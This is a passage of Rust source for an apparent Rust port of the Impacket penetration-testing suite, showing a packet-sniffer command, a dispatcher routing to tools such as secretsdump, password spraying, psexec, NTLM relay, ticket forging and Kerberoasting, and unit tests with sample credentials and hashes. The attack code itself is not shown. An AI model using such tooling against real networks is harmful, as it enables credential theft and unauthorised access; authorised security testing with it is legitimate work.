        println!("  Dissects SMB2/3, DCE/RPC, Kerberos, LDAP, TDS, MQTT, and RDP protocol frames.");
        println!();
        println!("Options:");
        println!("  -pcap <FILE>       Parse and dissect packets from offline PCAP capture file");
        println!("  -filter <PORT>     Filter packets by TCP/UDP port (e.g. 445, 135, 88, 389, 1433)");
        println!("  -count <N>         Maximum packets to dissect (default 100)");
        println!("  -test              Run synthetic packet decoder test across all supported protocols");
        return;
    }

    let mut pcap_file: Option<String> = None;
    let mut filter_port: Option<u16> = None;
    let mut max_count = 100usize;
    let mut run_test = false;

    let mut i = 0;
    while i < args.len() {
        if args[i] == "-pcap" && i + 1 < args.len() {
            pcap_file = Some(args[i + 1].clone());
            i += 2;
        } else if args[i] == "-filter" && i + 1 < args.len() {
            filter_port = args[i + 1].parse().ok();
            i += 2;
        } else if (args[i] == "-count" || args[i] == "-c") && i + 1 < args.len() {
            max_count = args[i + 1].parse().unwrap_or(100);
            i += 2;
        } else if args[i] == "-test" {
            run_test = true;
            i += 1;
        } else {
            i += 1;
        }
    }

    if run_test {
        println!("[*] Running synthetic protocol dissector benchmark...");
        run_sniffer_dissector_tests();
        return;
    }

    if let Some(ref path) = pcap_file {
        parse_pcap_file(path, filter_port, max_count);
        return;
    }

    println!("[-] No PCAP capture file specified.");
    println!("[*] Usage: impacket-rs sniffer -pcap <capture.pcap> [-filter <PORT>] [-count <N>]");
    println!("[*] Or run synthetic test suite: impacket-rs sniffer -test");
}

fn main() {
    let all_args: Vec<String> = env::args().collect();
    let raw_name = all_args.first().map(|p| {
        std::path::Path::new(p)
            .file_name()
            .and_then(std::ffi::OsStr::to_str)
            .unwrap_or("")
    }).unwrap_or("");
    let prog_name = raw_name
        .trim_end_matches(".exe")
        .trim_end_matches(".py");

    let args: Vec<String> = if prog_name != "impacket-rs" && !prog_name.is_empty() && prog_name != "impacket" {
        let mut a = vec![prog_name.to_string()];
        a.extend(all_args.into_iter().skip(1));
        a
    } else {
        all_args.into_iter().skip(1).collect()
    };

    if args.is_empty() {
        print_usage();
        return;
    }

    let first = args[0].as_str();
    if first == "-h" || first == "--help" || first == "-help" || first == "help" {
        if args.len() > 1 {
            help::print_tool_help(&args[1]);
        } else {
            print_usage();
        }
        return;
    }

    if args.len() > 1 && args[1..].iter().any(|a| a == "-h" || a == "--help" || a == "-help") {
        help::print_tool_help(first);
        return;
    }

    match args.first().map(String::as_str) {
        Some("hosts") => cmd_hosts(&args[1..]),
        Some("creds") | Some("credentials") => cmd_creds(&args[1..]),
        Some("scan") | Some("prober") | Some("netexec") | Some("nxc") => cmd_scan(&args[1..]),
        Some("cldap") | Some("cldap-ping") => cmd_cldap(&args[1..]),
        Some("kerbrute") | Some("spray") | Some("passwordspray") => cmd_kerbrute(&args[1..]),
        Some("audit") | Some("winpwn") => cmd_audit(&args[1..]),
        Some("DumpNTLMInfo") | Some("dump-ntlm-info") => cmd_dump_ntlm_info(&args[1..]),
        Some("GetNPUsers") | Some("get-np-users") => cmd_get_np_users(&args[1..]),
        Some("GetUserSPNs") | Some("get-user-spns") => cmd_get_user_spns(&args[1..]),
        Some("GetADUsers") | Some("get-ad-users") => cmd_get_ad_users(&args[1..]),
        Some("GetADComputers") | Some("get-ad-computers") => cmd_get_ad_computers(&args[1..]),
        Some("GetLAPSPassword") | Some("getlapspassword") | Some("get-laps-password") => {
            cmd_get_laps_password(&args[1..])
        }
        Some("getGMSAPassword") | Some("getgmsapassword") | Some("get-gmsa-password") | Some("gmsadumper") | Some("gmsa") => {
            cmd_get_gmsa_password(&args[1..])
        }
        Some("CheckLDAPStatus") | Some("checkldapstatus") | Some("check-ldap-status") => {
            cmd_check_ldap_status(&args[1..])
        }
        Some("addcomputer") | Some("add-computer") => cmd_addcomputer(&args[1..]),
        Some("badsuccessor") | Some("bad-successor") | Some("dmsa") => cmd_badsuccessor(&args[1..]),
        Some("dacledit") | Some("dacl-edit") => cmd_dacledit(&args[1..]),
        Some("owneredit") | Some("owner-edit") => cmd_owneredit(&args[1..]),
        Some("dnstool") | Some("dns-tool") => cmd_dnstool(&args[1..]),
        Some("ldapsearch") => cmd_ldapsearch(&args[1..]),
        Some("ldapclient") | Some("ldap-client") | Some("ldap_shell") | Some("ldapshell") => {
            cmd_ldapclient(&args[1..])
        }
        Some("dfsclient") | Some("dfs-client") | Some("dfssearch") | Some("dfs-search") => {
            cmd_dfsclient(&args[1..])
        }
        Some("certipy") | Some("adcs") => cmd_certipy(&args[1..]),
        Some("whisker") | Some("shadowcred") | Some("shadow-credentials") => {
            cmd_whisker(&args[1..])
        }
        Some("bloodhound") | Some("bloodhound-ce") | Some("bloodhoundce") => {
            cmd_bloodhound(&args[1..])
        }
        Some("coerce") => cmd_coerce(&args[1..]),
        Some("getTGT") | Some("get-tgt") => cmd_get_tgt(&args[1..]),
        Some("getST") | Some("get-st") => cmd_get_st(&args[1..]),
        Some("getArch") | Some("getarch") | Some("get-arch") => cmd_get_arch(&args[1..]),
        Some("machine_role") | Some("machinerole") | Some("machine-role") => {
            cmd_machine_role(&args[1..])
        }
        Some("rpcdump") => cmd_rpcdump(&args[1..]),
        Some("rpcmap") => cmd_rpcmap(&args[1..]),
        Some("oxidquery") | Some("oxid-query") => cmd_oxidquery(&args[1..]),
        Some("lookupsid") => cmd_lookupsid(&args[1..]),
        Some("samrdump") => cmd_samrdump(&args[1..]),
        Some("samedit") | Some("sam-edit") => cmd_samedit(&args[1..]),
        Some("changepasswd") | Some("change-passwd") => cmd_changepasswd(&args[1..]),
        Some("netview") => cmd_netview(&args[1..]),
        Some("netfiles") | Some("net-files") => {
            let mut v = args[1..].to_vec();
            if v.is_empty() {
                cmd_netview(&[]);
                return;
            }
            if !v.iter().any(|a| a == "-files" || a == "-file") {
                v.push("-files".to_string());
            }
            cmd_netview(&v);
        }
        Some("reg") => cmd_reg(&args[1..]),
        Some("services") => cmd_services(&args[1..]),
        Some("mssqlclient") | Some("mssql-client") => cmd_mssqlclient(&args[1..]),
        Some("mssqlinstance") | Some("mssql-instance") => cmd_mssqlinstance(&args[1..]),
        Some("checkMSSQLStatus") | Some("checkmssqlstatus") | Some("check-mssql-status") => {
            cmd_check_mssql_status(&args[1..])
        }
        Some("attrib") => cmd_attrib(&args[1..]),
        Some("filetime") => cmd_filetime(&args[1..]),
        Some("smbclient") => cmd_smbclient(&args[1..]),
        Some("smbserver") | Some("smb-server") => cmd_smbserver(&args[1..]),
        Some("psexec") => cmd_psexec(&args[1..]),
        Some("smbexec") => cmd_smbexec(&args[1..]),
        Some("atexec") => cmd_atexec(&args[1..]),
        Some("atq") | Some("tsch") => cmd_atq(&args[1..]),
        Some("eventlog") | Some("event-log") => cmd_eventlog(&args[1..]),
        Some("wmiexec") => cmd_wmiexec(&args[1..]),
        Some("dcomexec") => cmd_dcomexec(&args[1..]),
        Some("cap-audit") | Some("cap_audit") => cmd_cap_audit(&args[1..]),
        Some("secretsdump") => cmd_secretsdump(&args[1..]),
        Some("secretsdump-local") => cmd_secretsdump_local(&args[1..]),
        Some("regsecrets") | Some("reg-secrets") => cmd_regsecrets(&args[1..]),
        Some("ntdsdump") | Some("ntds-dump") => cmd_ntdsdump(&args[1..]),
        Some("esentutl") => cmd_esentutl(&args[1..]),
        Some("dpapi") => cmd_dpapi(&args[1..]),
        Some("dpapidump") | Some("dpapi-dump") => cmd_dpapidump(&args[1..]),
        Some("backupkey") | Some("backupkeys") | Some("bkrp") => cmd_backupkey(&args[1..]),
        Some("Get-GPPPassword")
        | Some("get-gpppassword")
        | Some("get-gpp-password")
        | Some("gpp-password")
        | Some("gpp") => cmd_gpp_password(&args[1..]),
        Some("ticketConverter") | Some("ticket-converter") => cmd_ticket_converter(&args[1..]),
        Some("ticketer") => cmd_ticketer(&args[1..]),
        Some("describeTicket") | Some("describe-ticket") => cmd_describe_ticket(&args[1..]),
        Some("klist") => cmd_klist(&args[1..]),
        Some("net") => cmd_net(&args[1..]),
        Some("wmiquery") | Some("wmi-query") => cmd_wmiquery(&args[1..]),
        Some("wmipersist") | Some("wmi-persist") => cmd_wmipersist(&args[1..]),
        Some("wspsearch") | Some("wsp-search") => cmd_wspsearch(&args[1..]),
        Some("rdp_check") | Some("rdp-check") => cmd_rdp_check(&args[1..]),
        Some("registry-read") | Some("registry_read") => cmd_registry_read(&args[1..]),
        Some("tstool") | Some("ts-tool") => cmd_tstool(&args[1..]),
        Some("ping") | Some("ping6") => cmd_ping(&args[1..]),
        Some("tracer") => cmd_tracer(&args[1..]),
        Some("sniffer") => cmd_sniffer(&args[1..]),
        Some("mqtt_check") | Some("mqtt-check") => cmd_mqtt_check(&args[1..]),
        Some("getPac")
        | Some("get-pac")
        | Some("GetUserPAC")
        | Some("getuserpac")
        | Some("get-user-pac") => {
            cmd_get_user_pac(&args[1..])
        }
        Some("rbcd") => cmd_rbcd(&args[1..]),
        Some("findDelegation") | Some("find-delegation") => cmd_find_delegation(&args[1..]),
        Some("trueTree") | Some("true-tree") | Some("truetree") => cmd_true_tree(&args[1..]),
        Some("raiseChild") | Some("raise-child") | Some("raisechild") => cmd_raise_child(&args[1..]),
        Some("smbpasswd") | Some("smb-passwd") => cmd_smbpasswd(&args[1..]),
        Some("split") => cmd_split(&args[1..]),
        Some("ntlmrelayx") | Some("relay") => cmd_ntlmrelayx(&args[1..]),
        Some("compat-matrix") => cmd_compat_matrix(),
        Some("parse-target") => cmd_parse_target(&args[1..]),
        Some("ntlm-hash") => cmd_ntlm_hash(&args[1..]),
        Some("krb5-asreq") => cmd_krb5_asreq(&args[1..]),
        Some("smb-negotiate") => cmd_smb_negotiate(&args[1..]),
        Some("rpc-interfaces") => cmd_rpc_interfaces(),
        Some("bench-ndr") => cmd_bench_ndr(&args[1..]),
        Some("completions") | Some("completion") => cmd_completions(&args[1..]),
        Some("opsec") => cmd_opsec(&args[1..]),
        Some("keylistattack") | Some("keylistdump") | Some("keylist") => {
            cmd_keylistattack(&args[1..])
        }
        _ => print_usage(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_parse_target_with_proxy_flags() {
        let args1 = vec![
            "corp/user:pass@10.0.0.1".to_string(),
            "-proxy".to_string(),
            "socks5://127.0.0.1:1080".to_string(),
        ];
        let spec1 = parse_target_with_hashes(&args1).unwrap();
        assert_eq!(spec1.remote_name, "10.0.0.1");
        assert!(spec1.proxy.is_some());
        let proxy1 = spec1.proxy.unwrap();
        assert_eq!(proxy1.proxy_type, impacket_core::ProxyType::Socks5);
        assert_eq!(proxy1.host, "127.0.0.1");
        assert_eq!(proxy1.port, 1080);

        let args2 = vec![
            "admin:Pass123@dc.corp.local".to_string(),
            "--proxy".to_string(),
            "http://proxy.corp.internal:8080".to_string(),
        ];
        let spec2 = parse_target_with_hashes(&args2).unwrap();
        assert_eq!(spec2.remote_name, "dc.corp.local");
        assert!(spec2.proxy.is_some());
        let proxy2 = spec2.proxy.unwrap();
        assert_eq!(proxy2.proxy_type, impacket_core::ProxyType::HttpConnect);
        assert_eq!(proxy2.host, "proxy.corp.internal");
        assert_eq!(proxy2.port, 8080);
    }

    #[test]
    fn test_gmsa_offline_parsing_and_kerberos_keys() {
        let blob = impacket_sam::ManagedPasswordBlob {
            version: 1,
            current_password: "ComplexGmsaP@ssword2026!#$".into(),
            current_nt_hash: impacket_sam::compute_nt_hash("ComplexGmsaP@ssword2026!#$"),
            previous_password: Some("OldGmsaP@ssword2025!".into()),
            previous_nt_hash: Some(impacket_sam::compute_nt_hash("OldGmsaP@ssword2025!")),
            query_interval: 25920000000000,
            unchanged_interval: 25920000000000,
        };
        let bytes = blob.to_bytes();
        let hex_str = impacket_core::encode_hex(&bytes);
        let parsed = impacket_sam::ManagedPasswordBlob::parse(&impacket_core::decode_hex(&hex_str).unwrap()).unwrap();
        assert_eq!(parsed.current_password, "ComplexGmsaP@ssword2026!#$");
        assert_eq!(parsed.previous_password.as_deref(), Some("OldGmsaP@ssword2025!"));

        let salt = format!("{}{}", "CORP.LOCAL", "svc_gmsa$");
        let aes256 = string_to_key_aes256(&parsed.current_password, &salt, 4096);
        let aes128 = string_to_key_aes128(&parsed.current_password, &salt, 4096);
        assert_eq!(aes256.len(), 32);
        assert_eq!(aes128.len(), 16);
    }

    #[test]
    fn test_backupkey_action_guid_constants_and_stub() {
        use impacket_msrpc::bkrp::{
            build_backupr_key_stub, BACKUPKEY_BACKUP_GUID, BACKUPKEY_RESTORE_GUID,
            BACKUPKEY_RESTORE_GUID_WIN2K, BACKUPKEY_RETRIEVE_BACKUP_KEY_GUID,
        };
        assert_eq!(BACKUPKEY_RETRIEVE_BACKUP_KEY_GUID.len(), 16);
        assert_eq!(BACKUPKEY_RESTORE_GUID.len(), 16);
        assert_eq!(BACKUPKEY_BACKUP_GUID.len(), 16);
        assert_eq!(BACKUPKEY_RESTORE_GUID_WIN2K.len(), 16);

        let stub = build_backupr_key_stub(&BACKUPKEY_RETRIEVE_BACKUP_KEY_GUID, None, 0);
        assert!(!stub.is_empty());
    }

    #[test]
    fn test_parse_get_user_spns_options() {
        let args_default = vec!["corp/user:pass@10.0.0.1".to_string()];
        let opts_default = parse_get_user_spns_options(&args_default).unwrap();
        assert!(!opts_default.do_request);
        assert_eq!(opts_default.requested_etypes, vec![KerberosEType::Rc4Hmac]);
        assert!(opts_default.target_user.is_none());
        assert!(opts_default.output_file.is_none());

        let args_aes = vec![
            "corp/user:pass@10.0.0.1".to_string(),
            "-request".to_string(),
            "-aes".to_string(),
            "-outputfile".to_string(),
            "hashes.txt".to_string(),
            "-user".to_string(),
            "sql_svc".to_string(),
            "-spn".to_string(),
            "MSSQLSvc/db.corp.local:1433".to_string(),
        ];
        let opts_aes = parse_get_user_spns_options(&args_aes).unwrap();
        assert!(opts_aes.do_request);
        assert_eq!(
            opts_aes.requested_etypes,
            vec![
                KerberosEType::Aes256CtsHmacSha1_96,
                KerberosEType::Aes128CtsHmacSha1_96,
            ]
        );
        assert_eq!(opts_aes.output_file.as_deref(), Some("hashes.txt"));
        assert_eq!(opts_aes.target_user.as_deref(), Some("sql_svc"));
        assert_eq!(
            opts_aes.target_spn.as_deref(),
            Some("MSSQLSvc/db.corp.local:1433")
        );

        let args_all = vec![
            "target".to_string(),
            "-etype".to_string(),
            "all".to_string(),
        ];
        let opts_all = parse_get_user_spns_options(&args_all).unwrap();
        assert_eq!(
            opts_all.requested_etypes,
            vec![
                KerberosEType::Rc4Hmac,
                KerberosEType::Aes256CtsHmacSha1_96,
                KerberosEType::Aes128CtsHmacSha1_96,
                KerberosEType::Aes256CtsHmacSha384_192,
                KerberosEType::Aes128CtsHmacSha256_128,
            ]
        );

        let args_bad = vec![
            "target".to_string(),
            "-etype".to_string(),
            "invalid".to_string(),
        ];
        assert!(parse_get_user_spns_options(&args_bad).is_err());
    }

    #[test]
    fn test_shell_completions_generation() {
        let bash = completions::generate_bash();
        assert!(bash.contains("_impacket_rs_complete"));
        assert!(bash.contains("complete -F _impacket_rs_complete impacket-rs"));
        assert!(bash.contains("bloodhound"));
        assert!(bash.contains("secretsdump"));
        assert!(bash.contains("coerce"));

        let zsh = completions::generate_zsh();
        assert!(zsh.contains("#compdef impacket-rs impacket"));
        assert!(zsh.contains("_impacket_rs"));
        assert!(zsh.contains("bloodhound"));

        let fish = completions::generate_fish();
        assert!(fish.contains("complete -c impacket-rs"));
        assert!(fish.contains("complete -c impacket"));
        assert!(fish.contains("__fish_impacket_rs_no_subcommand"));

        let pwsh = completions::generate_powershell();
        assert!(pwsh.contains("Register-ArgumentCompleter"));
        assert!(pwsh.contains("impacket-rs"));
    }

    #[test]
    fn test_parse_target_with_universal_credential_flags() {
        let args = vec![
            "corp.local/admin@192.168.1.10".to_string(),
            "-p".to_string(),
            "Secret123!".to_string(),
            "-dc-ip".to_string(),
            "192.168.1.1".to_string(),
            "-target-ip".to_string(),
            "192.168.1.10".to_string(),
            "-k".to_string(),
        ];
        let spec = parse_target_with_hashes(&args).unwrap();
        assert_eq!(spec.domain, "corp.local");
        assert_eq!(spec.username, "admin");
        assert_eq!(spec.password.as_ref().map(|p| p.expose_secret()), Some("Secret123!"));
        assert_eq!(spec.dc_ip.as_deref(), Some("192.168.1.1"));
        assert_eq!(spec.target_ip.as_deref(), Some("192.168.1.10"));
        assert!(spec.use_kerberos);

        // Test -hashes and -aesKey
        let args_hash = vec![
            "admin@10.0.0.1".to_string(),
            "-hashes".to_string(),
            ":31d6cfe0d16ae931b73c59d7e0c089c0".to_string(),
            "-aesKey".to_string(),
            "00112233445566778899aabbccddeeff00112233445566778899aabbccddeeff".to_string(),
        ];
        let spec_hash = parse_target_with_hashes(&args_hash).unwrap();
        assert!(spec_hash.hashes.is_some());
        assert!(spec_hash.aes_key.is_some());
        assert_eq!(spec_hash.aes_key.as_ref().unwrap().len(), 32);
        assert!(spec_hash.use_kerberos);
    }

    #[test]
    fn test_sniffer_synthetic_dissector_suite() {
        run_sniffer_dissector_tests();
    }
}
